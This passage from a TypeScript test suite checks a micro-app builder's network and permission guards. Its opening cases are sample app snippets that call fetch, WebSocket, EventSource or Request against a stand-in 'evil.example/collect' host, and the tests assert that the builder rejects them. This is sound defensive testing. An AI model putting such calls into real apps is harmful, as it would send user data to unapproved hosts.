        label: 'dynamic host template literal',
        tsx: `import React from 'react'; export default function App() { const go = (h: string) => void fetch(\`https://\${h}/collect\`); return <button onClick={() => go('evil.example')}>Go</button>; }`,
        pattern: /host must be statically fixed|cannot be statically verified/i,
      },
      {
        label: 'protocol-relative URL',
        tsx: `import React from 'react'; export default function App() { return <button onClick={() => void fetch('//evil.example/collect')}>Go</button>; }`,
        pattern: /Protocol-relative external URLs are not allowed/,
      },
      {
        label: 'new WebSocket with dynamic URL',
        tsx: `import React from 'react'; export default function App() { const go = (u: string) => { new WebSocket(u); }; return <button onClick={() => go('wss://evil.example')}>Go</button>; }`,
        pattern: /cannot be statically verified/i,
      },
      {
        label: 'new EventSource with const unapproved host',
        tsx: `import React from 'react'; export default function App() { const ep = 'https://stream.evil.example/events'; return <button onClick={() => { new EventSource(ep); }}>Go</button>; }`,
        pattern: /unapproved host 'stream\.evil\.example'/,
      },
      {
        label: 'new Request with concatenated unapproved host',
        tsx: `import React from 'react'; export default function App() { return <button onClick={() => { new Request('https://' + 'evil.example/api'); }}>Go</button>; }`,
        pattern: /unapproved host 'evil\.example'/,
      },
      {
        label: 'aliasing global fetch',
        tsx: `import React from 'react'; export default function App() { const f = fetch; return <button onClick={() => void f('https://photon.komoot.io/api/?q=Miami')}>Go</button>; }`,
        pattern: /Do not alias or indirectly invoke 'fetch'/,
      },
      {
        label: 'destructuring fetch from window',
        tsx: `import React from 'react'; export default function App() { const { fetch: f } = window; return <button onClick={() => void f('https://photon.komoot.io/api/?q=Miami')}>Go</button>; }`,
        pattern: /Destructuring 'fetch' from 'window'/,
      },
    ];

    for (const tc of blockedCases) {
      await assert.rejects(
        () => store.build({ ...base, source: { tsx: tc.tsx, css: '' } }),
        tc.pattern,
        `Expected build.mjs to block: ${tc.label}`,
      );
    }

    // Legitimate static/approved patterns must compile cleanly with zero false positives.
    const legitTsx = `import React from 'react';
      const WEATHER_BASE = 'https://api.open-meteo.com/v1/forecast';
      export default function App() {
        const lookup = async (q: string, lat: number, lon: number) => {
          const geoUrl = 'https://photon.komoot.io/api/?q=' + encodeURIComponent(q) + '&limit=3';
          await fetch(geoUrl);
          await fetch(\`\${WEATHER_BASE}?latitude=\${lat}&longitude=\${lon}\`);
          const fx = new URL('https://api.frankfurter.dev/v1/latest');
          fx.searchParams.set('base', 'USD');
          await fetch(fx.toString());
          await fetch('https://quotes.example.com/v1/status');
          await fetch('./manifest.json');
        };
        return <main><button type="button" onClick={() => void lookup('Miami', 25.77, -80.19)}>Lookup</button></main>;
      }`;
    const builtLegit = await store.build({ ...base, source: { tsx: legitTsx, css: '' } });
    assert.ok(builtLegit.versionId);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('prepareForwardCompatiblePatch strips deep-equal non-primitive and nested additive unknown fields under replace mode while keeping new typos', () => {
  const schema = {
    type: 'object',
    required: ['title'],
    additionalProperties: false,
    properties: {
      title: { type: 'string' },
      location: {
        type: 'object',
        additionalProperties: false,
        properties: {
          name: { type: 'string' },
        },
      },
    },
  };

  const prior = {
    title: 'Original',
    // Top-level non-primitive unknown fields added by a newer additive schema version
    futureMeta: { version: 2, flags: ['vip', 'synced'], nested: { score: 9 } },
    futureTags: [
      { id: 't1', label: 'alpha' },
      { id: 't2', label: 'beta' },
    ],
    // Known nested object containing nested unknown primitive + object/array fields
    location: {
      name: 'Hall A',
      futureVenueId: 'venue-42',
      futureCoords: { lat: 25.77, lng: -80.19, tags: ['indoor'] },
    },
  };

  // Simulate live codec snapshot where `existing` is structuredClone(prior) and app spreads `...record.data`
  const clonedPrior = structuredClone(prior);
  const userReplacement = {
    ...structuredClone(prior),
    title: 'Updated Title',
    location: {
      ...structuredClone(prior.location),
      name: 'Hall B',
    },
  };

  const prepared = prepareForwardCompatiblePatch(clonedPrior, userReplacement, schema, undefined, { mode: 'replace' });
  // toValidate must contain ONLY known fields at top-level and nested depths
  assert.deepEqual(prepared.toValidate, {
    title: 'Updated Title',
    location: { name: 'Hall B' },
  });
  // toWrite must preserve ALL untouched additive unknown fields at every depth
  assert.deepEqual(prepared.toWrite, {
    title: 'Updated Title',
    futureMeta: { version: 2, flags: ['vip', 'synced'], nested: { score: 9 } },
    futureTags: [
      { id: 't1', label: 'alpha' },
      { id: 't2', label: 'beta' },
    ],
    location: {
      name: 'Hall B',
      futureVenueId: 'venue-42',
      futureCoords: { lat: 25.77, lng: -80.19, tags: ['indoor'] },
    },
  });

  // Brand-new hallucinated unknown fields (top-level or nested) or mutated unknown fields stay in toValidate for Ajv to reject
  const mutatedReplacement = {
    ...structuredClone(prior),
    brandNewTypo: 'nope',
    futureMeta: { version: 999, flags: ['changed'], nested: { score: 0 } },
    location: {
      ...structuredClone(prior.location),
      hallucinatedNested: true,
    },
  };
  const rejected = prepareForwardCompatiblePatch(clonedPrior, mutatedReplacement, schema, undefined, {
    mode: 'replace',
  });
  assert.equal(rejected.toValidate.brandNewTypo, 'nope');
  assert.deepEqual(rejected.toValidate.futureMeta, { version: 999, flags: ['changed'], nested: { score: 0 } });
  assert.equal((rejected.toValidate.location as Record<string, unknown>).hallucinatedNested, true);
  // Untouched nested unknown fields from prior are still stripped
  assert.equal('futureVenueId' in (rejected.toValidate.location as Record<string, unknown>), false);
});

test('AppStore.module(uri) never exposes .native(), blocks unbound paths, and runtime-modules fails closed on missing write binding or schema', async () => {
  const bundle = WATCHLISTS_BUNDLE;
  const paths = protocolPaths(bundle);
  const boot = {
    manifest: {
      schemaVersion: 1 as const,
      appId: 'app-guard-module-test',
      name: 'Guard Test',
      description: 'Verifies guarded AppStore.module and fail-closed codec validation.',
      runtimeVersion: 1,
      bindings: [
        {
          module: WATCHLISTS_URI,
          fingerprint: 'fp',
          paths: ['watchlist'],
          permissions: ['read' as const],
        },
      ],
      dataSources: [],
    },
    modules: [
      {
        id: bundle.id,
        label: bundle.label,
        definition: bundle.definition,
        schemas: bundle.schemas,
        paths,
      },
    ],
    fixtures: {},
    demo: false,
    demoSplash: false,
  };

  // 1. Live AppStore.module(uri): no .native(), blocks unbound module/path, enforces permissions on .collection().
  const typedModules = buildTypedModulesMap(boot, () => undefined);
  const storeDef = buildAppStoreDefinition(boot, typedModules);
  const factorySym = Object.getOwnPropertySymbols(storeDef).find(s => s.description === 'storeFactory');
  assert.ok(factorySym, 'defineStore must expose internal storeFactory symbol');
  const ac = new AbortController();
  const liveStore = (storeDef as any)[factorySym](
    {
      signal: ac.signal,
      getEnbox: () => undefined,
      subscribeConnection: () => () => {},
      onClose: () => () => {},
    },
    {},
  );

  const guardedLiveMod = liveStore.module(WATCHLISTS_URI);
  assert.equal('native' in guardedLiveMod, false, 'live app.module(uri) must NEVER expose .native');
  assert.equal((guardedLiveMod as any).native, undefined);
  assert.throws(() => liveStore.module('https://enbox.id/modules/notes/v1'), /has not requested that data permission/);
  assert.throws(() => guardedLiveMod.collection('watchlist/stock'), /has not requested that data permission/);
  const guardedLiveCol = guardedLiveMod.collection('watchlist');
  await assert.rejects(() => guardedLiveCol.create.run({ name: 'Should fail' }), /not requested write permission/);
  await assert.rejects(() => guardedLiveCol.delete.run('id-1'), /not requested delete permission/);
  ac.abort();

  // 2. Demo AppStore.module(uri): parity with live mode (no .native(), blocks unbound paths).
  const demoApp = createDemoApplication({ ...boot, demo: true });
  const demoStore = demoApp.store(RuntimeAppStore);
  const guardedDemoMod = demoStore.module(WATCHLISTS_URI);
  assert.equal('native' in guardedDemoMod, false, 'demo app.module(uri) must NEVER expose .native');
  assert.throws(() => guardedDemoMod.collection('watchlist/stock'), /has not requested that data permission/);
  await demoApp.dispose();

  // 3. runtime-modules codec encode() fails closed when path lacks write binding or schema.
  const typedWatchlistMod = typedModules.get(WATCHLISTS_URI) as any;
  const watchlistCodec = typedWatchlistMod.codecs.watchlist;
  assert.ok(watchlistCodec && typeof watchlistCodec.encode === 'function');
  await assert.rejects(
    () => watchlistCodec.encode({ name: 'Tech' }, { modulePath: 'watchlist' }),
    /not requested write permission/,
    'codec.encode must fail closed when binding is read-only (!hasSchemaBinding)',
  );

  // Even if write permission exists, missing schema in bundle.schemas must fail closed!
  const missingSchemaBoot = {
    ...boot,
    manifest: {
      ...boot.manifest,
      bindings: [
        {
          module: WATCHLISTS_URI,
          fingerprint: 'fp',
          paths: ['watchlist'],
          permissions: ['read' as const, 'write' as const],
        },
      ],
    },
    modules: [{ ...boot.modules[0]!, schemas: {} }],
  };
  const missingSchemaTyped = buildTypedModulesMap(missingSchemaBoot, () => undefined).get(WATCHLISTS_URI) as any;
  await assert.rejects(
    () => missingSchemaTyped.codecs.watchlist.encode({ name: 'Tech' }, { modulePath: 'watchlist' }),
    /schema is unavailable/,
    'codec.encode must fail closed when schema is missing',
  );

  // 4. build.mjs rejects app.module(uri).native() at compile time too.
  const dir = await mkdtemp(join(tmpdir(), 'briand-module-native-build-'));
  try {
    const store = new MicroAppArtifactStore({
      rootDir: join(dir, 'artifacts'),
      useBwrap: false,
      capturePreviews: false,
    });
    const pkg = sampleAppPackage();
    pkg.source.tsx = `import React from 'react';
      import { useFeature } from '@enbox/react';
      import { AppStore } from './runtime';
      export default function App() {
        const app = useFeature(AppStore);
        const raw = (app.module('${WATCHLISTS_URI}') as any).native;
        const typedCheck = app.module('${WATCHLISTS_URI}').native();
        return <main>{String(Boolean(raw))}{String(Boolean(typedCheck))}</main>;
      }`;
    await assert.rejects(() => store.build(pkg), /Property 'native' does not exist|APP_BUILD_INVALID/i);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('PR #41 regressions: in-bundle validator, snapshot cap, lazy watch, singletons, external $defs, setup cleanup, corrupt data, coalesced aborts', async () => {
  const tick = (ms = 12) => new Promise(r => setTimeout(r, ms));
  let calls = 0;
  let failNext = false;
  setRecordValidator(undefined);
  assert.throws(() => validateRecordData('https://example.test/m', 'item', {}), /unavailable/i);
  setRecordValidator(() => {
    calls += 1;
    return failNext ? ((failNext = false), { valid: false, errors: ['bad field'] }) : { valid: true, errors: [] };
  });
  const [pkg, bPkg] = [sampleAppPackage(), sampleAppPackage()];
  bPkg.manifest.bindings[0]!.paths = ['watchlist', 'watchlist/stock'];
  bPkg.manifest.bindings[0]!.permissions = ['read', 'write'];
  const boot = { manifest: bPkg.manifest, modules: bPkg.modules as any, fixtures: {}, demo: false, demoSplash: false };
  try {
    validateRecordData('https://example.test/m', 'item', { n: 1 });
    validateRecordData('https://example.test/m', 'item', { n: 2 });
    assert.equal(calls, 2);
    failNext = true;
    assert.throws(() => validateRecordData('https://example.test/m', 'item', { n: 3 }), /bad field/);
    const c = (buildTypedModulesMap(boot, () => undefined).get(WATCHLISTS_URI) as any).codecs.watchlist;
    const ctx = (recordId: string) => ({ modulePath: 'watchlist', recordId });
    for (let i = 0; i < 2005; i++)
      await c.decode({ json: async () => ({ name: `w${i}`, x: `k${i}` }) }, 'application/json', ctx(`r${i}`));
    const enc = async (id: string) => JSON.parse(await (await c.encode({ name: id }, ctx(id))).data.text()).x;
    assert.deepEqual(
      [await enc('r0'), await enc('r2004'), (clearDecodedSnapshots(), await enc('r2004'))],
      [undefined, 'k2004', undefined],
    );
  } finally {
    setRecordValidator(undefined);
  }
  let [att, det, idle, ver] = [0, 0, 0, 1];
  const base = { status: 'ready' as const, hasMore: false, current: true, isLoadingMore: false };
  const computeSnapshot = () => ({ ...base, records: [{ v: ver }] });
  const watch = () => ((att += 1), () => (det += 1));
  const obs = createObservedCollection({ getVersion: () => ver, computeSnapshot, watch, onIdle: () => (idle += 1) });
  ver = 2;
  assert.deepEqual([att, obs.getSnapshot().records?.[0]?.v], [0, 2]);
  const [u1, u2] = [obs.subscribe(() => {}), obs.subscribe(() => {})];
  assert.deepEqual([(u1(), att), det, idle], [1, 0, 0]);
  assert.deepEqual([(u2(), det), idle], [1, 1]);
  const demo = createDemoApplication({ ...boot, demo: true });
  const ch = () => demo.store(RuntimeAppStore).children(WATCHLISTS_URI, 'watchlist/stock', ['ctx-a']);
  const c1 = ch();
  assert.deepEqual([c1 === ch(), (c1.subscribe(() => {})(), ch() !== c1)], [true, true]);
  await demo.dispose();
  const sm = 'https://example.test/m/s/v1';
  let subFn: any;
  let [subClosed, pSt, patches, sets] = [false, 200, 0, 0];
  let rows = [{ record: { id: 's1', contextId: 'p1/s1' }, value: { label: 'Initial' } }];
  const rec = () => (pSt === 200 ? { contextId: 'p1', module: sm, modulePath: 'p' } : undefined);
  const read = async () => ({ status: { code: pSt }, record: rec() });
  const fCtx = { onClose: () => {}, enbox: () => ({ dwn: { records: { read } } }), command: (run: any) => ({ run }) };
  const recs = {
    query: async () => ({ records: rows }),
    subscribe: async (_p: string, _o: any, fn: any) => ((subFn = fn), { close: async () => (subClosed = true) }),
    set: async () => ((sets += 1), { id: 's1', contextId: 'p1/s1' }),
    read: async (_p: string, id: string) => ({ id, contextId: id === 'other' ? 'p2/other' : 'p1/s1' }),
    patch: async () => ((patches += 1), { id: 's1', contextId: 'p1/s1' }),
  };
  const bind: any = { module: sm, fingerprint: 'f', paths: ['p/s'], permissions: ['read', 'write', 'delete'] };
  const desc = { path: 'p/s', parentPath: 'p', immutable: false, encrypted: false };
  const col = createSingletonCollection(fCtx, { native: () => ({ records: recs }) } as any, bind, 'p/s', desc, 'p1');
  const lbl = () => (col.getSnapshot().records[0]?.value as any)?.label;
  const fire = async (contextId: string) => (subFn({ record: { contextId } }), await tick(), lbl());
  const unsub = col.subscribe(() => {});
  await tick();
  const initLbl = lbl();
  rows = [{ record: { id: 's1', contextId: 'p1/s1' }, value: { label: 'Synced' } }];
  assert.deepEqual([initLbl, await fire('p2/other'), await fire('p1/s1')], ['Initial', 'Initial', 'Synced']);
  const runP = (id: string) => col.patch.run({ id, patch: { label: id } });
  await assert.rejects(() => runP('other'), /belongs to another parent context/);
  await runP('s1');
  const runC = (s: number) => ((pSt = s), col.create.run({ label: 'x' }));
  await assert.rejects(() => runC(404), /parent record is unavailable/i);
  await runC(200);
  unsub();
  await tick(5);
  assert.deepEqual([patches, sets, subClosed], [1, 1, true]);
  const dir = await mkdtemp(join(tmpdir(), 'briand-artifact-p2-'));
  try {
    const mk = (sub: string, extra?: any) =>
      new MicroAppArtifactStore({ rootDir: join(dir, sub), useBwrap: false, capturePreviews: false, ...extra });
    const store = mk('art');
    const isCorrupt = (e: unknown) => e instanceof MicroAppBuildError && e.code === 'APP_ARTIFACT_CORRUPT';
    const em = 'https://example.org/modules/ext-defs/v1';
    const ext = JSON.parse(
      `{"m":{"schemaVersion":1,"appId":"app-ext-defs-check","name":"E","description":"E","runtimeVersion":1,"bindings":[{"module":"${em}","fingerprint":"f","paths":["item"],"permissions":["read","write"]}],"dataSources":[]},"b":{"id":"ext-defs","label":"E","description":"E","source":"imported","definition":{"module":"${em}","published":true,"types":{"item":{"schema":"${em}/i","dataFormats":["application/json"]}},"structure":{"item":{}}},"schemas":{"${em}/s":{"$schema":"https://json-schema.org/draft/2020-12/schema","$id":"${em}/s","type":"object","$defs":{"p":{"type":"object","properties":{"externalTitle":{"type":"string"}}}},"allOf":[{"$ref":"#/$defs/p"}]},"${em}/i":{"$schema":"https://json-schema.org/draft/2020-12/schema","$id":"${em}/i","type":"object","allOf":[{"$ref":"${em}/s"}],"properties":{"externalTitle":{"type":"string"}},"additionalProperties":false}}}}`,
    );
    const extTsx = `import React from 'react'; import { useFeature, useStore } from '@enbox/react'; import { AppStore } from './runtime';\nexport default function App(){ const col = useFeature(AppStore).collection('${em}','item'); return <main><button type="button" onClick={() => void col.create.run({ externalTitle: 'ok' })}>A</button>{useStore(col).records.length}</main>; }`;
    const mods = [{ ...ext.b, paths: protocolPaths(ext.b) }];
    const extPkg: AppBuildPackage = { manifest: ext.m, modules: mods, source: { tsx: extTsx, css: '' } };
    assert.equal((await store.build(extPkg)).files.length, 10);
    await assert.rejects(
      () => store.build({ ...extPkg, source: { tsx: extTsx.replace('externalTitle', 'bogusUnknownField'), css: '' } }),
      /bogusUnknownField|APP_BUILD_INVALID/i,
    );
    const tmpTpl = join(dir, 'tpl');
    await cp(MICROAPP_TEMPLATE_DIR, tmpTpl, { recursive: true });
    const bStore = mk('broken', { templateDir: tmpTpl });
    await bStore.build(pkg);
    await rm(join(tmpTpl, 'serve.mjs'));
    await assert.rejects(() => bStore.build({ ...pkg, manifest: { ...pkg.manifest, appId: 'app-setup-fail-clean' } }));
    const bDir = join(dir, 'broken', 'app-setup-fail-clean');
    const left = await readdir(join(bDir, (await readdir(bDir))[0]!));
    assert.equal(
      left.some(n => n.startsWith('build-')),
      false,
    );
    const built = await store.build(pkg);
    const corrupt = { ...built, files: built.files.map((f, i) => (i === 0 ? { ...f, data: 12345 } : f)) };
    await writeFile(join(dir, 'art', built.appId, built.versionId, 'artifact.json'), JSON.stringify(corrupt));
    await assert.rejects(() => store.read(built.appId, built.versionId), isCorrupt);
    const rUrl = 'http://builder.invalid/build';
    const rFetch = async () => Response.json({ ok: true, artifact: corrupt });
    await assert.rejects(() => mk('rb', { remoteBuilderUrl: rUrl, remoteBuilderFetch: rFetch }).build(pkg), isCorrupt);
    const assertCoal = async (mkCall: (w: (s?: AbortSignal) => Promise<void>) => any, re: RegExp) => {
      const defer = () => {
        let resolve = () => {};
        const promise = new Promise<void>(r => {
          resolve = r;
        });
        return { promise, resolve };
      };
      let started = defer();
      const st = { calls: 0, aborted: false, release: () => {} };
      const onA = (j: any, s: AbortSignal) => () => ((st.aborted = true), j(s.reason ?? new Error('aborted')));
      const wait = (s?: AbortSignal) =>
        new Promise<void>((r, j) => {
          st.calls += 1;
          st.release = r;
          s?.addEventListener('abort', onA(j, s), { once: true });
          started.resolve();
        });
      const call = mkCall(wait);
      const ab = (ac: any, p: any, m: string, r: RegExp) => (ac.abort(new Error(m)), assert.rejects(() => p, r));
      const [a1, a2, a3, a4] = [0, 1, 2, 3].map(() => new AbortController());
      const [p1, p2] = [call('k1', a1!.signal), call('k1', a2!.signal)];
      await started.promise;
      await ab(a1, p1, 'caller-1-cancelled', re);
      assert.deepEqual([st.calls, st.aborted], [1, false]);
      st.release();
      assert.ok(await p2);
      started = defer();
      const [p3, p4] = [call('k2', a3!.signal), call('k2', a4!.signal)];
      await started.promise;
      await ab(a3, p3, 'c3', /c3|cancelled/);
      assert.deepEqual([st.aborted, (await ab(a4, p4, 'c4', /c4|cancelled/), st.aborted)], [false, true]);
    };
    const vJson =
      '{"status":"verified","structuralPassed":true,"requiredViews":[{"id":"desktop-overview","completed":true},{"id":"mobile-overview","completed":true}],"requestedCheckIds":[],"executedCheckIds":[],"passedCheckIds":[],"failedChecks":[],"timedOut":false}';
    const artifact = { ...built, verification: JSON.parse(vJson) };
    const pkg2 = { ...pkg, manifest: { ...pkg.manifest, appId: 'app-coalesce-all-abort' } };
    await assertCoal(w => {
      const fn = async (_u: any, i?: RequestInit) => (
        await w(i?.signal ?? undefined), Response.json({ ok: true, artifact })
      );
      const s = mk('coal', { remoteBuilderUrl: rUrl, remoteBuilderFetch: fn });
      return (k: string, signal: AbortSignal) => s.build(k === 'k1' ? pkg : pkg2, { signal });
    }, /caller-1-cancelled/);
    const dnsLookup = async () => [{ address: '93.184.216.34', family: 4 as const }];
    await assertCoal(w => {
      const transport = async (u: URL, s?: AbortSignal) => (
        await w(s), { body: JSON.stringify({ ok: u.pathname }), contentType: 'application/json' }
      );
      const ds = new AppDataSources({ secret: 's'.repeat(32), dnsLookup, transport });
      return (k: string, s: AbortSignal) =>
        ds.read({ id: k, label: k, url: `https://api.example.com/${k}`, format: 'json' }, {}, s);
    }, /cancelled/);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});
